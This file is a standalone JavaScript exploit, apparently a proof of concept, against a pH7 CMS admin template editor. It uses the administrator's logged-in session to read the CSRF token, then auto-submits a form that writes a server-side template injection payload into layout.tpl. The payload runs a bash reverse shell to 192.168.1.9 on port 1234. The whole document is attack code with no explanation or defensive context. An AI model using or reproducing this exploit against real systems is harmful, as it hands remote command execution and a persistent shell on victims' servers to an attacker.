const target = "http://localhost/ph7/admin123/file/publicEdit?file=templates/themes/base/tpl/layout.tpl";
async function exploit() {
    try {
        // Retrieve the edit form with the authenticated session
        const response = await fetch(target, {
            credentials: "include"
        });
        const html = await response.text();
        const doc = new DOMParser().parseFromString(html, "text/html");
        // Extract CSRF token
        const token = doc.querySelector('input[name="security_token"]')?.value;
        if (!token) {
            console.error("No security_token field found");
            return;
        }
        // Build POST form
        const form = document.createElement("form");
        form.action = target;
        form.method = "POST";
        const fields = {
            submit_file: "form_file",
            security_token: token,
            content: "{{ system('bash -c \"bash -i >& /dev/tcp/192.168.1.9/1234 0>&1\"') }}"
        };
        for (const [name, value] of Object.entries(fields)) {
            const input = document.createElement("input");
            input.type = "hidden";
            input.name = name;
            input.value = value;
            form.appendChild(input);
        }
        document.body.appendChild(form);
        form.submit();
    } catch (e) {
        console.error("Blocked:", e);
    }
}
exploit();
